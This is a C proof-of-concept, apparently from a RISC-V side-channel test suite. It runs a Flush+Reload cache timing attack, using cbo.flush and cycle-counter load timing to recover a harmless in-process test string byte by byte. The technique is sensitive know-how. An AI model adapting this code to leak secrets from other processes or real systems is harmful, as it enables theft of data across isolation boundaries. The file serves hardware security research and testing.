#include "riscv_cache_utils.h"

enum {
    ROUNDS_PER_BYTE = 350,
    DEFAULT_ATTEMPTS = 10
};

static uint8_t *probe_array;
static const uint8_t secret[] = "RV Flush+Reload OK";

__attribute__((noinline)) static void victim_access(uint8_t secret_byte) {
    volatile uint8_t *addr = &probe_array[secret_byte * RISCV_PROBE_STRIDE];
    riscv_cache_sink ^= *addr;
}

static struct riscv_byte_recovery recover_byte(uint8_t secret_byte, uint64_t threshold) {
    int scores[RISCV_PROBE_VALUES] = {0};

    for (int round = 0; round < ROUNDS_PER_BYTE; round++) {
        riscv_flush_probe_array(probe_array);
        victim_access(secret_byte);

        for (int i = 0; i < RISCV_PROBE_VALUES; i++) {
            int candidate = riscv_mix_index(i);
            uint64_t ticks = riscv_time_load(&probe_array[candidate * RISCV_PROBE_STRIDE]);
            if (ticks <= threshold) {
                scores[candidate]++;
            }
        }
    }

    return riscv_rank_byte_scores(scores);
}

int main(int argc, char **argv) {
    int attempts = riscv_parse_attempts(argc, argv, DEFAULT_ATTEMPTS);
    (void)riscv_pin_to_cpu0();

    if (!riscv_probe_cycle_counter()) {
        fprintf(stderr, "riscv_flush_reload requires user-mode access to the cycle CSR.\n");
        return 2;
    }
    if (!riscv_probe_flush_instruction()) {
        fprintf(stderr, "riscv_flush_reload requires Zicbom 'cbo.flush' usable from user mode; try riscv_prime_probe or riscv_evict_reload.\n");
        return 2;
    }

    probe_array = riscv_alloc_probe_array();
    struct riscv_load_calibration cal = riscv_calibrate_load_timing();
    size_t secret_len = sizeof(secret) - 1;
    size_t final_correct = 0;
    char recovered[sizeof(secret)] = {0};
    memset(recovered, '?', secret_len);

    printf("target: \"%s\"\n", (const char *)secret);
    for (size_t i = 0; i < secret_len; i++) {
        int aggregate_scores[RISCV_PROBE_VALUES] = {0};

        for (int attempt = 1; attempt <= attempts; attempt++) {
            struct riscv_byte_recovery result = recover_byte(secret[i], cal.threshold);
            aggregate_scores[result.best]++;
        }

        struct riscv_byte_recovery final = riscv_rank_byte_scores(aggregate_scores);
        recovered[i] = riscv_printable_byte(final.best);
        final_correct += final.best == secret[i];

        printf("recover[%02zu]: target='%c' recovered='%c' current=\"%s\"\n",
               i,
               riscv_printable_byte(secret[i]),
               riscv_printable_byte(final.best),
               recovered);
    }

    double success_rate = riscv_percent(final_correct, secret_len);
    printf("recovered: \"%s\"\n", recovered);

    free(probe_array);
    return success_rate >= 90.0 ? 0 : 1;
}
